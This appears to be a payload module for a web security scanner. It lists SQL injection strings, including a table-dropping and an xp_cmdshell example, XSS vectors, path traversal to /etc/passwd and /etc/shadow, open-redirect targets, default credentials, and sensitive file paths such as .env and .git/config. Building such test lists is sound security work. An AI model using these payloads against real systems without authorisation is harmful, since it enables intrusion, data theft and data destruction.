"""
payloads.py — All attack payloads used by the test modules.
"""

# ── SQL Injection ─────────────────────────────────────────────────────────────
SQLI_PAYLOADS = [
    "'",
    "''",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR '1'='1'/*",
    "') OR ('1'='1",
    "1 OR 1=1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "1' UNION SELECT NULL--",
    "1' UNION SELECT NULL,NULL--",
    "1' UNION SELECT NULL,NULL,NULL--",
    "' AND 1=1--",
    "' AND 1=2--",
    "' AND SLEEP(0)--",
    "admin'--",
    "admin'/*",
    "' OR 1=1#",
    "' OR 1=1--",
    "1; SELECT 1",
    "1; DROP TABLE users--",
    "'; EXEC xp_cmdshell('dir')--",
    "' HAVING 1=1--",
    "' GROUP BY 1--",
]

SQLI_TIME_PAYLOADS = [
    "1'; WAITFOR DELAY '0:0:5'--",
    "1; WAITFOR DELAY '0:0:5'--",
    "'; SELECT SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "1 AND SLEEP(5)",
    "'; SELECT pg_sleep(5)--",
    "1'; SELECT pg_sleep(5)--",
    "1 OR SLEEP(5)",
]

# ── XSS ───────────────────────────────────────────────────────────────────────
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<script>alert('xss')</script>",
    '"><script>alert(1)</script>',
    "'><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror='alert(1)'>",
    "<svg onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    '"><img src=x onerror=alert(1)>',
    "<iframe src=javascript:alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>",
    "<video><source onerror=alert(1)>",
    "';alert(1)//",
    '";alert(1)//',
    "<script>alert(document.domain)</script>",
    "<ScRiPt>alert(1)</ScRiPt>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
]

# ── Path Traversal / LFI ──────────────────────────────────────────────────────
PATH_TRAVERSAL_PAYLOADS = [
    "../etc/passwd",
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\.\\windows\\win.ini",
    "..%5C..%5C..%5Cwindows%5Cwin.ini",
    "/etc/passwd",
    "/etc/shadow",
    "C:\\Windows\\win.ini",
    "/proc/self/environ",
    "/proc/version",
]

# ── Open Redirect ─────────────────────────────────────────────────────────────
OPEN_REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "//evil.com/",
    "https://evil.com/path",
    "/\\evil.com",
    "//evil.com%2F",
    "/%09/evil.com",
    "/evil.com/%2E%2E",
    "https:evil.com",
    "https://legitimate.com@evil.com",
]

# ── HTTP Methods ──────────────────────────────────────────────────────────────
HTTP_METHODS = [
    "GET", "POST", "PUT", "DELETE", "PATCH",
    "OPTIONS", "HEAD", "TRACE", "TRACK", "DEBUG",
    "CONNECT", "MOVE", "COPY", "PROPFIND",
]

# ── Default Credentials ───────────────────────────────────────────────────────
COMMON_USERNAMES = [
    "admin", "administrator", "root", "user", "test",
    "guest", "demo", "operator", "manager", "support",
]

COMMON_PASSWORDS = [
    "admin", "password", "123456", "admin123", "root",
    "test", "guest", "letmein", "welcome", "qwerty",
    "password123", "admin@123", "changeme", "default", "1234",
]

# ── Sensitive Paths ───────────────────────────────────────────────────────────
SENSITIVE_PATHS = [
    "/.env", "/.env.local", "/.env.production", "/.env.dev",
    "/.git/config", "/.git/HEAD", "/.git/COMMIT_EDITMSG",
    "/wp-config.php", "/config.php", "/configuration.php",
    "/dump.sql", "/database.sql", "/backup.sql", "/db.sql",
    "/phpinfo.php", "/info.php", "/test.php",
    "/.htpasswd", "/.htaccess",
    "/web.config", "/appsettings.json", "/appsettings.Development.json",
    "/config.yml", "/config.yaml", "/config.json",
    "/robots.txt", "/sitemap.xml",
    "/server-status", "/server-info",
    "/.DS_Store",
    "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/swagger.json", "/swagger.yaml", "/openapi.json", "/openapi.yaml",
    "/api/swagger.json", "/api/openapi.json",
    "/actuator", "/actuator/health", "/actuator/env", "/actuator/mappings",
    "/metrics", "/health", "/healthz", "/ready", "/readyz",
    "/admin", "/admin/", "/administrator",
    "/phpmyadmin", "/phpmyadmin/",
    "/.well-known/security.txt",
    "/package.json", "/composer.json", "/Gemfile",
]
